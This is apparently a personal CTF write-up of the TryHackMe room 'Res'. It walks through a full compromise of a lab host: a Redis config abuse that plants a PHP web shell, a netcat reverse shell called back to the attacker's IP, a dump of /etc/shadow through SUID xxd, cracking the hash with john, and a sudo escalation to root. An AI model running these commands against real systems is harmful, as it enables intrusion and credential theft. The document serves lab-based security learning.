---
date: 2023-12-22
modified: 2023-12-22
description: These notes are from a challenge I did @tryhackme called res.
tags:
- Tech
- Security
---

# Res

These notes are from a challenge I did @[tryhackme](https://tryhackme.com) called [res](https://tryhackme.com/room/res).

## Flag 1

Scanning the environment we find an apache web server and a redis database...

``` sh
sudo nmap -sC -sV -sS 10.10.103.145 -p-
```

In this lab, Redis accepts configuration changes and its service account can write into Apache's PHP-enabled web directory. This is configuration-dependent: modern Redis ACLs and protected configuration may reject it. Use the current room addresses, and record the original `dir` and `dbfilename` values before changing them.

``` sh
redis-cli -h 10.10.103.145
```

At the Redis prompt, check that each operation succeeds:

``` text
CONFIG GET dir
CONFIG GET dbfilename
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET test "<?php system($_GET['cmd']); ?>"
SAVE
```

`SET` alone does not write the file. [`SAVE`](https://redis.io/docs/latest/commands/save/) synchronously writes the whole dataset as a **binary RDB snapshot**, not a clean PHP source file, and returns `OK` on success. The embedded PHP can execute when Apache processes that file as PHP; surrounding RDB bytes may also appear in the response. Restore the recorded configuration afterward.

Before we visit our new page we should open a netcat session:

``` sh
nc -nvlp 667
```

Request `shell.php` from another attacker terminal. `cmd` must match the PHP parameter, and callback port **667** must match the listener. This command requires the target's Netcat variant to support `-e`:

``` sh
curl --get --data-urlencode 'cmd=nc 10.10.146.116 667 -e /bin/sh' 'http://10.10.103.145/shell.php'
```

Once we are successfully connected we can stabilize the shell and view the first flag:

``` sh
python3 -c 'import pty;pty.spawn("/bin/bash")'
cat /home/vianka/user.txt
```

## Flag 2

Lets have a look at the passwd

``` sh
cat /etc/passwd
```

Relevant recorded entry:

``` txt
vianka:x:1000:1000:Res,,,:/home/vianka:/bin/bash
```

The room's `xxd` executable has SUID set and retains the effective UID needed to read `/etc/shadow`. [This trick](https://gtfobins.github.io/gtfobins/xxd/) decodes its hex output back into plaintext:

``` sh
LFILE=/etc/shadow
xxd "$LFILE" | xxd -r
```

Recovered entry:

``` txt
vianka:$6$2p.tSTds$qWQfsXwXOAxGJUBuq2RFXqlKiql3jxlwEWZP6CWXm7kIbzR6WzlxHR.UHmi.hc1/TuUOUBo/jWQaQtGSXwvri0:18507:0:99999:7:::
```

Save the captured `/etc/passwd` text locally as `passwd.txt` and the **decoded shadow text**, not the hex dump, as `shadow.txt`. Then run these commands on the attacker machine. The `$6$` prefix denotes SHA-512 crypt, not raw SHA-512:

``` sh
unshadow passwd.txt shadow.txt > hash.txt
john --format=sha512crypt --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

Use the recovered password to switch to `vianka`, then inspect `sudo -l`. Root access depends on that account's permitted sudo commands, not on the account itself being root. The room permits the following escalation:

``` sh
su vianka
sudo -l
sudo su
cat /root/root.txt
```
